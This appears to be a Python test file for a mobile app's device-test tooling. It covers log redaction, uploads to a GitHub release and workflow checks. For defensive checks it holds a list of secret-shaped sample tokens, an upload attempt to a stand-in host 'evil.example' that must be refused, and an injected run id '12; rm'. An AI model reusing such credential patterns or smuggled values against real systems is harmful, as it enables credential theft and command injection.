        found = device_tests.maestro_commands(self.folder / "sign-in-maestro-debug")
        self.assertEqual(found, b"maestro commands: 1 completed, 2 failed, 1 skipped, 1 unknown\n"
                                b"maestro command 2: tapOnElement FAILED\n"
                                b"maestro command 4: unknown FAILED\n"
                                b"maestro exceptions: java.lang.IllegalStateException, dev.mobile.maestro.DriverError\n")
        for secret in (TOKEN.encode(), b"chat.header", b"secret.app", b"<b>"):
            self.assertNotIn(secret, found, "no selector, text, message or odd name is kept")
        (debug / "commands-(Sign in with a test session).json").write_text("{not json")
        self.assertEqual(device_tests.maestro_commands(self.folder / "sign-in-maestro-debug").splitlines()[0],
                         b"maestro commands: unreadable")
        self.assertEqual(device_tests.maestro_commands(self.folder / "none"), b"", "no debug output: nothing")

    def test_a_failed_flows_maestro_lines_come_first_redacted_and_capped(self):
        emulator = FakeEmulator()
        flow = (b"Launch app... COMPLETED\n" + b"".join(b"Tap on id: step%d... COMPLETED\n" % i for i in range(60)) +
                b"Assert that id: chats is visible... FAILED\n" + b"session " + TOKEN.encode() + b"\n")
        with patch("device_tests.subprocess.run", side_effect=emulator):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            emulator.log = b""
            diagnostics.keep(self.folder, "sign-in", TOKEN, flow=flow)
        text = (self.folder / "sign-in.diag.txt").read_bytes()
        self.assertTrue(text.startswith(b"== maestro flow ==\n"), "kept even with nothing else to keep")
        self.assertIn(b"Assert that id: chats is visible... FAILED\n", text)
        self.assertNotIn(TOKEN.encode(), text, "redacted like every diag")
        self.assertNotIn(b"step0.", text, "its last FLOW_LINES alone")
        self.assertLessEqual(len(text.partition(b"== maestro flow ==\n")[2]), device_tests.MAX_DIAG // 16 + 32)
        self.assertEqual(diagnostics.dropped["sign-in"], 1, "the session's line is counted as dropped")
        self.assertTrue(publish.diagnostics_ok(text))

    def test_mays_network_failures_get_a_section_the_log_trim_never_loses_and_a_count(self):
        """may-app #1279: the debug Playground logs each failed request under MayNetwork (no URL, no token)."""
        failures = ("10-25 01:48:35.120  4315  4390 W MayNetwork: GET /v1/me java.net.UnknownHostException\n"
                    "W/MayNetwork( 4315): POST /v1/conversations/{id}/messages java.net.SocketTimeoutException\n")
        filler = "".join(f"10-25 01:49:{i % 60:02d}.000  4315  4331 D EGL_emulation: frame {i} {'drawn on time ' * 15}\n"
                         for i in range(4000))
        emulator = FakeEmulator()
        with patch("device_tests.subprocess.run", side_effect=emulator):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            emulator.log = (failures + "I/Other: NotMayNetwork: not counted\n" +
                            f"W MayNetwork: GET /v1/me Bearer {TOKEN}\n" + filler).encode()
            diagnostics.keep(self.folder, "chat", TOKEN)
        text = (self.folder / "chat.diag.txt").read_text()
        network, logcat = text.split("== logcat ==\n")
        self.assertTrue(network.startswith("== network ==\n"))
        self.assertIn("GET /v1/me java.net.UnknownHostException", network)
        self.assertIn("SocketTimeoutException", network)
        self.assertNotIn("UnknownHostException", logcat, "the trimmed log kept only its newest lines")
        self.assertNotIn(TOKEN, text)
        self.assertNotIn("NotMayNetwork", network)
        self.assertEqual(diagnostics.network, 2, "the failure line carrying the session is dropped, not counted")
        self.assertLessEqual(len(text.encode()), device_tests.MAX_DIAG)

    # Lines that passed both kept_lines and diagnostics_ok before #108's security read; each is dropped now.
    GAPS = ('{"token":"Zm9vYmFy"}', '{"access_token": "abc"}', "GET /oauth/cb?access_token=abc&x=1",
            "GET /oauth/cb?code=4/0Adeu5", "x-api-key: abc", "using sk-ant-api03-abcdef", "AIzaSyA1234567890abcdefghij",
            "secret=abc", "password=hunter2", "session=deadbeef", "digest 0123456789abcdef0123456789abcdef",
            "blob QUJDREVGR0hJSktMTU5PUFFSU1RVVldYWVphYmNkZWZnaA==", "may-key=1", "x may%5Ftest%5Fsession y",
            "may_test_session=abc", "id_token=abc",
            # From the security read of #110: prefixed opaque keys, which no session token passed in would catch.
            "charge with sk_live_51HabcdefGHIJKLMNOP", "pk_test_TYooMQauvdEDq54NiTphI7jx",
            "clone ghp_16C7e42F292c6912E7710c838347Ae178B4a", "post xoxb-123456789012-abcdef")

    def test_each_reported_gap_is_dropped_by_the_writer_and_refused_by_publish(self):
        """The coordinator's security read of #108: one test per pattern, in both places."""
        for line in self.GAPS:
            with self.subTest(line=line):
                kept, dropped = device_tests.kept_lines(line.encode() + b"\n", "")
                self.assertEqual((kept, dropped), (b"", 1))
                self.assertFalse(publish.diagnostics_ok(line.encode() + b"\n"))

    def test_every_address_keeps_its_domain_alone_and_masking_twice_changes_nothing(self):
        for line, masked in (("mail sam%40example.com", "mail ***%40example.com"),
                             ("from o'brien@example.com", "from ***@example.com"),
                             ("from a!b@example.com", "from ***@example.com"),
                             ("to " + "q.r" * 30 + "@example.com", "to ***@example.com"),
                             ("dev user@localhost here", "dev ***@localhost here"),
                             ("odd a@b.cc@d.ee", "odd ***@b.cc@d.ee")):
            with self.subTest(line=line):
                kept, _ = device_tests.kept_lines(line.encode() + b"\n", "")
                self.assertEqual(kept, masked.encode() + b"\n")
                self.assertEqual(device_tests.kept_lines(kept, ""), (kept, 0), "masking twice changes nothing")
                self.assertTrue(publish.diagnostics_ok(kept), "a file the writer made is never refused")

    def test_publish_judges_line_by_line_as_the_writer_does(self):
        """A pattern spanning a newline made publish refuse a file the writer had kept."""
        kept, _ = device_tests.kept_lines(b"I/May: may_screen =\nZm9vYmFyYmF6cXV4cXV1eHF1dXg\nok\n", "")
        self.assertTrue(publish.diagnostics_ok(kept))
        stack = (b'"main" prio=5 tid=1 Blocked\n  | group="main" sCount=1 obj=0x72a3b8f0 self=0xb400007a1c2c5c00\n'
                 b"  at io.github.mayassistant.may.ui.ChatScreenKt$ChatScreen$1.invoke(ChatScreen.kt:123)\n"
                 b"I/InputDispatcher: KeyEvent { action=ACTION_DOWN, keyCode=KEYCODE_BACK }\n")
        self.assertEqual(device_tests.kept_lines(stack, ""), (stack, 0), "an ANR's main thread survives whole")

    def test_no_credential_survives_and_email_addresses_keep_their_domain_alone(self):
        """Coordinator, 24 Oct: refresh tokens, cookies, may_* keys with opaque values, and email addresses."""
        opaque = "Zm9vYmFyYmF6cXV4cXV1eHF1dXg"
        log = ("I/May: refresh_token=" + opaque + "\n"
               "D/OkHttp: Set-Cookie: sid=" + opaque + "; HttpOnly\n"
               "D/OkHttp: Cookie: sid=" + opaque + "\n"
               "D/May: may_agent_key=" + opaque + "\n"
               'D/May: {"may_device_token": "' + opaque + '"}\n'
               "I/May: signed in as sam.avery+qa@example.com from qa-40113277692@staging.may.example\n"
               "I/May: may_screen=chats\n"
               "I/Choreographer: Skipped 42 frames\n").encode()
        emulator = FakeEmulator(log=log)
        with patch("device_tests.subprocess.run", side_effect=emulator):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            diagnostics.keep(self.folder, "sign-in", TOKEN)
        text = (self.folder / "sign-in.diag.txt").read_text()
        for secret in (opaque, "sam.avery", "qa-40113277692@", "Cookie"):
            self.assertNotIn(secret, text)
        self.assertIn("signed in as ***@example.com from ***@staging.may.example", text)
        self.assertIn("may_screen=chats", text, "a short may_* value is no credential")
        self.assertIn("Skipped 42 frames", text)
        self.assertEqual(diagnostics.dropped, {"sign-in": 5})
        self.assertTrue(publish.diagnostics_ok(text.encode()))
        self.assertFalse(publish.diagnostics_ok(b"I/May: sam@example.com\n"), "an unmasked address is refused")
        self.assertFalse(publish.diagnostics_ok(b"Cookie: x\n"))

    def test_a_file_stays_within_its_size_with_the_stacks_and_the_newest_log_lines(self):
        emulator = FakeEmulator(crashes=[])
        with patch("device_tests.subprocess.run", side_effect=emulator):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            emulator.crashes.append(b'"main" crashed\n' + b"x" * (device_tests.MAX_DIAG * 2))
            emulator.log = b"".join(b"I/May: line %06d\n" % n for n in range(60000)) + b"I/May: the newest line\n"
            diagnostics.keep(self.folder, "chat", "")
        data = (self.folder / "chat.diag.txt").read_bytes()
        self.assertLessEqual(len(data), device_tests.MAX_DIAG)
        self.assertIn(b'"main" crashed', data)
        self.assertTrue(data.endswith(b"I/May: the newest line\n"))
        self.assertEqual(diagnostics.crashes, 1)

    def test_stray_bytes_never_take_a_file_over_its_size(self):
        emulator = FakeEmulator(log=b"I/May: \xff\xfe\n" * (device_tests.MAX_DIAG // 8))
        with patch("device_tests.subprocess.run", side_effect=emulator):
            device_tests.Diagnostics("/sdk/adb", {}).keep(self.folder, "chat", "")
        data = (self.folder / "chat.diag.txt").read_bytes()
        self.assertLessEqual(len(data), device_tests.MAX_DIAG, "each stray byte becomes three once replaced")
        data.decode("utf-8")

    def test_a_failed_read_or_the_dropboxs_rotation_never_makes_old_entries_new(self):
        """The security read of #108: one failed dumpsys reset the count, so the next scenario took every old entry."""
        answers = {"data_app_anr": dropbox_at((1, b"old one"), (2, b"old two"))}

        def run(argv, **kwargs):
            out = answers.get(argv[5], b"") if argv[1:5] == ["shell", "dumpsys", "dropbox", "--print"] else b""
            if out is None:
                raise subprocess.TimeoutExpired(argv, 60)
            return answered(argv, kwargs, 0, out)

        with patch("device_tests.subprocess.run", side_effect=run):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            answers["data_app_anr"] = None  # dumpsys hangs once
            diagnostics.keep(self.folder, "sign-in", "")
            answers["data_app_anr"] = dropbox_at((2, b"old two"), (3, b"new three"))  # rotated: old one gone
            diagnostics.keep(self.folder, "chat", "")
        kept = self.folder / "chat.diag.txt"
        self.assertTrue(kept.is_file(), "the new entry is kept")
        text = kept.read_text()
        self.assertIn("new three", text)
        for old in ("old one", "old two"):
            self.assertNotIn(old, text)
        self.assertEqual(diagnostics.anrs, 1)

    def test_an_emulator_that_does_not_answer_never_stops_the_run(self):
        with patch("device_tests.subprocess.run", side_effect=FakeEmulator(fail=True)):
            diagnostics = device_tests.Diagnostics("/sdk/adb", {})
            diagnostics.keep(self.folder, "sign-in", TOKEN)
        self.assertEqual(list(self.folder.iterdir()), [])
        self.assertEqual(diagnostics.kept, 0)

    def test_the_emulator_settles_before_the_app_is_installed(self):
        now, sleeps, answers = [0], [], iter([b"\n", b"9.10 4.00 1.00 3/400 99\n", b"1\n", b"3.50 2.00 1.00 3/400 99\n",
                                               b"1\n", b"1.20 2.00 1.00 3/400 99\n"])

        def run(argv, **kwargs):
            return answered(argv, kwargs, 0, next(answers))

        log = self.folder / "log"
        with patch("device_tests.subprocess.run", side_effect=run):
            settled = device_tests.settle_boot("/sdk/adb", {}, log, clock=lambda: now[0],
                                               sleep=lambda seconds: sleeps.append(seconds) or now.__setitem__(0, now[0] + seconds))
        self.assertTrue(settled)
        self.assertEqual(sleeps, [5, 5], "dev.bootcomplete first, then a load average under SETTLE_LOAD")
        self.assertEqual(log.read_bytes(), b"emulator settled\n")

    def test_an_emulator_that_never_settles_still_runs_after_the_ceiling(self):
        now = [0]

        def run(argv, **kwargs):
            return answered(argv, kwargs, 0, b"1\n" if "getprop" in argv else b"8.00 8.00 8.00 3/400 99\n")

        log = self.folder / "log"
        with patch("device_tests.subprocess.run", side_effect=run):
            settled = device_tests.settle_boot("/sdk/adb", {}, log, clock=lambda: now[0],
                                               sleep=lambda seconds: now.__setitem__(0, now[0] + seconds))
        self.assertFalse(settled)
        self.assertEqual(now[0], device_tests.SETTLE_SECONDS)
        self.assertEqual(log.read_bytes(), b"emulator did not settle; going on\n")

    def test_the_first_scenario_waits_for_the_emulators_network_to_validate(self):
        """Run 40148200485: Android chat, first after boot, sent nothing to staging for 99 s ("Can't reach May")."""
        waiting = (b"NetworkAgentInfo{network{100} nc{[ Transports: WIFI Capabilities: NOT_METERED&INTERNET&"
                   b"NOT_RESTRICTED&TRUSTED&NOT_VPN&NOT_ROAMING ]}}\n")
        validated = waiting.replace(b"NOT_VPN&", b"NOT_VPN&VALIDATED&")
        now, sleeps, answers, calls = [0], [], iter([waiting, b"", validated]), []

        def run(argv, **kwargs):
            calls.append(argv[1:])
            return answered(argv, kwargs, 0, next(answers))

        with patch("device_tests.subprocess.run", side_effect=run):
            waited = device_tests.network_ready("/sdk/adb", {}, clock=lambda: now[0],
                                                sleep=lambda seconds: sleeps.append(seconds) or now.__setitem__(0, now[0] + seconds))
        self.assertEqual(waited, 6)
        self.assertEqual(sleeps, [3, 3])
        self.assertEqual(calls, [["shell", "dumpsys", "connectivity"]] * 3)

    def test_a_network_that_never_validates_still_runs_after_the_ceiling(self):
        now = [0]
        partial = b"nc{[ Transports: WIFI Capabilities: INTERNET&PARTIAL_CONNECTIVITY&NOT_VALIDATED_X ]}\n"
        with patch("device_tests.subprocess.run", side_effect=lambda argv, **kwargs: answered(argv, kwargs, 0, partial)):
            waited = device_tests.network_ready("/sdk/adb", {}, clock=lambda: now[0],
                                                sleep=lambda seconds: now.__setitem__(0, now[0] + seconds))
        self.assertIsNone(waited)
        self.assertEqual(now[0], device_tests.NETWORK_SECONDS)

    def test_a_failed_or_hung_dumpsys_is_not_a_ready_network(self):
        now = [0]
        validated = b"nc{[ Transports: WIFI Capabilities: INTERNET&VALIDATED ]}\n"
        with patch("device_tests.subprocess.run", side_effect=lambda argv, **kwargs: answered(argv, kwargs, 1, validated)):
            self.assertIsNone(device_tests.network_ready("/sdk/adb", {}, clock=lambda: now[0],
                                                         sleep=lambda seconds: now.__setitem__(0, now[0] + seconds)))

    def test_boot_settles_the_emulator_before_returning(self):
        with patch("device_tests.settle_boot") as settle, \
                patch("device_tests.flows.sdk", return_value=Path("/sdk")), \
                patch("device_tests.flows.sdk_tool", side_effect=lambda home, tool: str(home / tool)), \
                patch("device_tests.subprocess.run", side_effect=lambda argv, **k: answered(argv, k, 0, b"1\n")), \
                patch("device_tests.subprocess.Popen"), patch("device_tests.flows.run_private", return_value=0):
            device_tests.boot(self.folder, self.folder / "log")
        self.assertEqual(settle.call_count, 1)

    def test_a_secret_shaped_line_or_an_oversized_or_binary_file_is_dropped_at_publish(self):
        self.assertTrue(publish.diagnostics_ok(b'"main" prio=5\n'))
        self.assertFalse(publish.diagnostics_ok(b"Authorization: Bearer abc\n"))
        self.assertFalse(publish.diagnostics_ok(b"\xff\xfe"))
        self.assertFalse(publish.diagnostics_ok(b"x" * (device_tests.MAX_DIAG + 1)))


class FakeRenders:
    """may-renders' release API as device-release sees it, recording every call."""

    def __init__(self, existing=(), create=201, assets=(), upload=201, failing=()):
        self.calls, self.existing, self.create, self.assets, self.upload = [], list(existing), create, list(assets), upload
        self.failing = set(failing)

    def __call__(self, method, host, path, token, payload=None, data=None):
        self.calls.append((method, host, path, payload, data))
        base = "/repos/May-Assistant/may-renders"
        if method == "POST" and path == base + "/releases":
            return self.create, ({"id": 77} if self.create == 201 else None)
        if method == "GET" and path.startswith(base + "/releases/tags/"):
            return 200, {"id": 77}
        if method == "GET" and path == base + "/releases/77/assets?per_page=100":
            return 200, [{"name": name} for name in self.assets]
        if method == "POST" and host == publish.UPLOADS:
            return (500 if path.rsplit("=", 1)[1] in self.failing else self.upload), {}
        if method == "GET" and path == base + "/releases?per_page=100":
            return 200, self.existing
        if method == "DELETE":
            return 204, None
        raise AssertionError("unexpected call " + method + " " + path)


class ReleaseDeviceTests(unittest.TestCase):
    TOKEN = "github_pat_" + "x" * 30

    def setUp(self):
        self.directory = tempfile.TemporaryDirectory()
        self.root = Path(self.directory.name)
        self.videos = self.root / "may-private" / publish.VIDEOS / RUN / "android"
        self.videos.mkdir(parents=True)
        for name in ("sign-in.mp4", "connections-part1.mp4", "connections-part2.mp4"):
            (self.videos / name).write_bytes(MP4)

    def tearDown(self):
        self.directory.cleanup()

    def release(self, api, token=TOKEN):
        environ = {"RUNNER_TEMP": str(self.root)}
        if token is not None:
            environ["MAY_RENDERS_RELEASE_TOKEN"] = token
        with patch.dict(os.environ, environ, clear=True), patch("sys.stdout", new_callable=io.StringIO) as out:
            publish.release_device(api=api)
            self.assertNotIn("MAY_RENDERS_RELEASE_TOKEN", os.environ)
        return out.getvalue().strip()

    def test_uploads_each_recording_to_this_runs_release_and_keeps_ten(self):
        existing = [{"id": n, "tag_name": "device-tests-202610%02d-%012x" % (n, n), "created_at": "x"}
                    for n in range(1, 12)] + [{"id": 500, "tag_name": "v1.0"}]
        api = FakeRenders(existing=existing)
        self.assertEqual(self.release(api), f"May device tests: 3 recordings, 0 previews and 0 diagnostics uploaded to "
                                            f"the may-renders release for device-tests/{RUN}/ (10 releases kept, 1 "
                                            "removed)")
        create = api.calls[0]
        self.assertEqual(create[:3], ("POST", publish.API, "/repos/May-Assistant/may-renders/releases"))
        self.assertEqual((create[3]["tag_name"], create[3]["target_commitish"], create[3]["make_latest"]),
                         ("device-tests-" + RUN, "main", "false"))
        uploads = [c for c in api.calls if c[1] == publish.UPLOADS]
        self.assertEqual([c[2].rsplit("=", 1)[1] for c in uploads],
                         ["android-connections-part1.mp4", "android-connections-part2.mp4", "android-sign-in.mp4"])
        self.assertTrue(all(c[4] == MP4 for c in uploads))
        deleted = [c[2] for c in api.calls if c[0] == "DELETE"]
        self.assertEqual(deleted, ["/repos/May-Assistant/may-renders/releases/1",
                                   "/repos/May-Assistant/may-renders/git/refs/tags/device-tests-20261001-000000000001"],
                         "only the oldest device-tests release goes; other releases are never touched")

    def test_recordings_go_up_first_and_a_preview_that_fails_never_costs_them(self):
        """Review of #88: "x-preview.mp4" sorted before "x.mp4", and a failed preview upload aborted the recordings."""
        (self.videos / ("sign-in" + device_tests.PREVIEW)).write_bytes(MP4)
        (self.videos / ("connections" + device_tests.PREVIEW)).write_bytes(MP4)
        api = FakeRenders(failing=["android-connections.preview.mp4"])
        try:
            out = self.release(api)
        except publish.PublishError as error:
            self.fail(f"a preview upload failure stopped the release: {error}")
        names = [c[2].rsplit("=", 1)[1] for c in api.calls if c[1] == publish.UPLOADS]
        self.assertEqual(names[:3], ["android-connections-part1.mp4", "android-connections-part2.mp4",
                                     "android-sign-in.mp4"], "every recording before any preview")
        self.assertEqual(sorted(names[3:]), ["android-connections.preview.mp4", "android-sign-in.preview.mp4"])
        self.assertIn("3 recordings, 1 previews and 0 diagnostics uploaded", out, "previews are never counted as recordings")
        with self.assertRaises(publish.PublishError):
            self.release(FakeRenders(failing=["android-sign-in.mp4"]))

    def test_a_network_error_on_a_preview_never_skips_the_rest_or_the_pruning(self):
        """Re-review of #88: a reset connection or a short read on a preview propagated past prune_releases."""
        (self.videos / ("sign-in" + device_tests.PREVIEW)).write_bytes(MP4)
        (self.videos / ("connections" + device_tests.PREVIEW)).write_bytes(MP4)
        api = FakeRenders()

        def flaky(method, host, path, token, payload=None, data=None):
            if path.endswith("android-connections.preview.mp4"):
                raise http.client.IncompleteRead(b"")
            if path.endswith("android-sign-in.preview.mp4"):
                raise ConnectionResetError(104, "reset")
            return api(method, host, path, token, payload, data)

        try:
            out = self.release(flaky)
        except (OSError, http.client.HTTPException) as error:
            self.fail(f"a preview's network error stopped the release: {type(error).__name__}")
        self.assertIn("3 recordings, 0 previews and 0 diagnostics uploaded", out)
        self.assertIn("GET", [c[0] for c in api.calls if c[2].endswith("/releases?per_page=100")],
                      "the pruning still ran")

    def test_the_longest_scenario_ids_preview_is_a_file_and_an_asset_the_release_accepts(self):
        """Review of #88: a long id made "<id>-preview.mp4" too long for DEVICE_FILE, so it never uploaded."""
        longest = "s" * 48
        self.assertTrue(publish.DEVICE_FILE.fullmatch(longest + device_tests.PREVIEW))
        upload = next(pattern for method, host, pattern in publish.RELEASE_CALLS if host == publish.UPLOADS)
        self.assertTrue(re.fullmatch(upload, "/repos/May-Assistant/may-renders/releases/77/assets?name=" +
                                     publish.asset_name("ios", longest + device_tests.PREVIEW)))

    def test_diagnostics_go_up_after_the_recordings_and_a_failed_one_never_costs_them(self):
        (self.videos / ("sign-in" + device_tests.DIAG)).write_text('"main" prio=5\n')
        (self.videos / ("connections" + device_tests.DIAG)).write_text("log\n")
        api = FakeRenders(failing=["android-connections.diag.txt"])
        try:
            out = self.release(api)
        except publish.PublishError as error:
            self.fail(f"a diagnostics upload failure stopped the release: {error}")
        names = [c[2].rsplit("=", 1)[1] for c in api.calls if c[1] == publish.UPLOADS]
        self.assertEqual(names[:3], ["android-connections-part1.mp4", "android-connections-part2.mp4",
                                     "android-sign-in.mp4"], "every recording first")
        self.assertEqual(sorted(names[3:]), ["android-connections.diag.txt", "android-sign-in.diag.txt"])
        self.assertIn("3 recordings, 0 previews and 1 diagnostics uploaded", out)

    def test_a_diagnostics_asset_is_sent_as_text(self):
        sent = []

        class Reply(io.BytesIO):
            status = 201

            def __enter__(self):
                return self

            def __exit__(self, *exc):
                return False

        def urlopen(request, timeout):
            sent.append(request)
            return Reply(b"{}")

        path = "/repos/May-Assistant/may-renders/releases/77/assets?name=android-sign-in.diag.txt"
        with patch("publish.urllib.request.urlopen", side_effect=urlopen):
            self.assertEqual(publish.renders_api("POST", publish.UPLOADS, path, TOKEN, data=b"x")[0], 201)
            publish.renders_api("POST", publish.UPLOADS, path.replace(".diag.txt", ".mp4"), TOKEN, data=MP4)
        self.assertEqual([r.get_header("Content-type") for r in sent], ["text/plain; charset=utf-8", "video/mp4"])
        with self.assertRaises(PublishError):
            publish.renders_api("POST", publish.UPLOADS, path.replace(".diag.txt", ".txt"), TOKEN, data=b"x")

    def test_a_re_run_reuses_the_release_and_skips_assets_already_there(self):
        api = FakeRenders(create=422, assets=["android-sign-in.mp4"])
        self.assertIn("2 recordings, 0 previews and 0 diagnostics uploaded", self.release(api))
        self.assertIn(("GET", publish.API, f"/repos/May-Assistant/may-renders/releases/tags/device-tests-{RUN}", None,
                       None), api.calls)

    def test_a_failed_upload_stops_the_step(self):
        with self.assertRaises(PublishError):
            self.release(FakeRenders(upload=500))

    def test_without_the_token_or_recordings_nothing_is_called(self):
        def refuse(*args, **kwargs):
            raise AssertionError("called may-renders")

        self.assertEqual(self.release(refuse, token=None), "May device tests: MAY_RENDERS_RELEASE_TOKEN is not set in "
                                                           "may-device-tests; recordings stay only in the encrypted artifact")
        shutil.rmtree(self.root / "may-private")
        self.assertEqual(self.release(refuse), "May device tests: no recordings were decrypted, so none were uploaded")

    def test_only_may_renders_device_tests_releases_are_reachable(self):
        for method, host, path in (("GET", publish.API, "/repos/May-Assistant/may-app/releases?per_page=100"),
                                   ("DELETE", publish.API, "/repos/May-Assistant/may-renders/git/refs/heads/main"),
                                   ("DELETE", publish.API, "/repos/May-Assistant/may-renders/git/refs/tags/v1.0"),
                                   ("POST", "https://evil.example", "/repos/May-Assistant/may-renders/releases"),
                                   ("POST", publish.UPLOADS, "/repos/May-Assistant/may-renders/releases/7/assets?name=x.sh")):
            with self.subTest(path=path), patch("urllib.request.urlopen", side_effect=AssertionError("network")), \
                    self.assertRaises(PublishError):
                publish.renders_api(method, host, path, self.TOKEN)


class RunFolderTests(unittest.TestCase):
    """Run 40148200485 overwrote 40148178587's folder in may-renders: one may-app commit, one day."""

    SHA = "67f67b32057900000000000000000000000000ab"

    def folder(self, run):
        environ = {"GITHUB_RUN_ID": run} if run is not None else {}
        with patch("device_tests.head_revision", return_value=self.SHA), patch.dict(os.environ, environ, clear=True):
            return device_tests.run_folder(Path("/may-source"))

    def test_two_runs_of_one_commit_on_one_day_publish_to_two_folders(self):
        first, second = self.folder("40148178587"), self.folder("40148200485")
        self.assertNotEqual(first, second)
        self.assertRegex(first, r"^[0-9]{8}-67f67b320579-40148178587$")
        self.assertRegex(self.folder(None), r"^[0-9]{8}-67f67b320579$", "a local run has no run id")
        self.assertRegex(self.folder("12; rm"), r"^[0-9]{8}-67f67b320579$", "never a run id that is not digits")
        runs, removed = publish.runs_after([{"folder": first}], {"folder": second})
        self.assertEqual(([run["folder"] for run in runs], removed), ([second, first], []), "both kept in runs.json")

    def test_every_reader_takes_the_new_folder_and_still_the_old(self):
        new, old = "20261025-67f67b320579-40148200485", "20261024-8c4723335d19"
        for folder in (new, old):
            with self.subTest(folder=folder):
                self.assertTrue(device_tests.board.valid_folder(folder), "the board reads its date")
                self.assertTrue(publish.DEVICE_RUN.fullmatch(folder), "device-open and device-push")
                self.assertTrue(publish.RUN_FOLDER.fullmatch(folder), "runs.json")
                self.assertTrue(publish.RELEASE_TAG.fullmatch("device-tests-" + folder), "its release")
                paths = device_tests.board.previews_list([{"folder": folder, "results": {
                    "ios/chat": {"verdict": "fail", "preview": True, "videos": ["chat.mp4"]}}}], 10)
                self.assertEqual(paths, {f"media/{folder}/ios-chat.preview.mp4": {"tag": "device-tests-" + folder,
                                                                                  "asset": "ios-chat.preview.mp4"}},
                                 "the board's preview resolves to the run's own release")
        self.assertTrue(publish.RUN_FOLDER.fullmatch("67f67b320579"), "a renders folder is still a short sha")
        for bad in ("20261025-67f67b320579-0123", "20261025-67f67b320579-", "20261025-67f67b320579-401x"):
            self.assertFalse(device_tests.board.FOLDER.fullmatch(bad))


class BoundedOutputTests(unittest.TestCase):
    """The security read of #115: subprocess.run's kill-then-communicate waits for every holder of the output pipe."""

    def test_a_child_still_holding_the_output_never_blocks_the_read(self):
        started = time.monotonic()
        self.assertEqual(device_tests.bounded_output(["sh", "-c", "sleep 4 & echo kept"], {"PATH": "/usr/bin:/bin"}),
                         (0, b"kept\n"))
        self.assertLess(time.monotonic() - started, 3, "a pipe would have waited for the background sleep")

    def test_one_that_runs_too_long_is_killed_whole_and_read_as_no_answer(self):
        started = time.monotonic()
        self.assertIsNone(device_tests.bounded_output(["sh", "-c", "sleep 30 & sleep 30"], {"PATH": "/usr/bin:/bin"},
                                                      seconds=1))
        self.assertLess(time.monotonic() - started, 8)
        self.assertIsNone(device_tests.bounded_output(["/no/such/tool"], {}), "one that cannot start")

    def test_the_output_is_capped_and_adb_reads_only_a_clean_exit(self):
        self.assertEqual(device_tests.bounded_output(["sh", "-c", "printf 0123456789"], {"PATH": "/usr/bin:/bin"},
                                                     limit=4), (0, b"0123"))
        with patch("device_tests.bounded_output", return_value=(1, b"error")):
            self.assertIsNone(device_tests.adb_output("/sdk/adb", {}, ["logcat", "-d"]))
        with patch("device_tests.bounded_output", return_value=(0, b"lines")) as bounded:
            self.assertEqual(device_tests.adb_output("/sdk/adb", {"A": "1"}, ["logcat", "-d"]), b"lines")
        bounded.assert_called_once_with(["/sdk/adb", "logcat", "-d"], {"A": "1"})


class WorkflowPinTests(unittest.TestCase):
    def setUp(self):
        self.text = (ROOT / WORKFLOW).read_text()

    def flagged(self, text, message):
        problems = static_check.device_tests_workflow_problems(text)
        self.assertTrue(any(message in p for p in problems), problems)

    def test_the_committed_workflow_and_tool_pass(self):
        self.assertEqual(static_check.device_tests_workflow_problems(self.text), [])
        self.assertEqual(static_check.device_tests_print_problems(ROOT), [])

    def test_reduce_motion_is_a_boolean_on_by_default_read_by_the_ios_scenarios_step_alone(self):
        line = "          MAY_IOS_REDUCE_MOTION: ${{ inputs.ios_reduce_motion }}\n"
        self.assertEqual(self.text.count(line), 1)
        android = '        run: python3 -I -S -B tools/may_release/device_tests.py run --scenarios "$MAY_SCENARIOS"\n'
        self.flagged(self.text.replace(line, "").replace(android, line + android), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, line + line.replace("MAY_IOS", "MAY_ALSO")), "a secret, variable")
        self.flagged(self.text.replace("        type: boolean\n        default: false\n", "        type: string\n"
                                       "        default: \"\"\n"), "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans")
        self.flagged(self.text.replace("      ios_reduce_motion:\n", "      reduce_motion:\n"),
                     "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans")
        block = self.text[self.text.index("      ios_reduce_motion:\n"):self.text.index("      ios_diagnostics:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: true\n"), "on unless dispatched off")
        self.flagged(self.text.replace(block, block.replace("default: true", "default: false")),
                     "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans")

    def test_diagnostics_is_an_optional_boolean_read_by_the_ios_scenarios_step_alone(self):
        line = "          MAY_IOS_DIAGNOSTICS: ${{ inputs.ios_diagnostics }}\n"
        self.assertEqual(self.text.count(line), 1)
        android = '        run: python3 -I -S -B tools/may_release/device_tests.py run --scenarios "$MAY_SCENARIOS"\n'
        self.flagged(self.text.replace(line, "").replace(android, line + android), "a secret, variable or env entry")
        self.flagged(self.text.replace(line, ""), "a secret, variable or env entry")
        self.flagged(self.text.replace("      ios_diagnostics:\n", "      diagnostics:\n"),
                     "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans")
        block = self.text[self.text.index("      ios_diagnostics:\n"):self.text.index("      ios_log_changes:\n")]
        self.assertTrue(block.endswith("        type: boolean\n        default: true\n"), "on unless dispatched off")
        self.flagged(self.text.replace(block, block.replace("type: boolean", "type: string").replace(
            "default: true", 'default: ""')), "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans")
        self.flagged(self.text.replace(block, block.replace("default: true", "default: false")),
                     "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans")

    def test_the_change_log_is_its_own_boolean_off_unless_dispatched_read_by_the_ios_scenarios_step_alone(self):
        """may-app #1302: SwiftUI's change log brought the idle hang back, so it is apart from the watchdog and off
        unless dispatched true (coordinator, 26 Oct)."""
        message = "ios_diagnostics, ios_log_changes, ios_loop_census, ios_notif_spike, ios_push_tap and tidy_file_taxes booleans"
        line = "          MAY_IOS_LOG_CHANGES: ${{ inputs.ios_log_changes }}\n"
        self.assertEqual(self.text.count(line), 1)
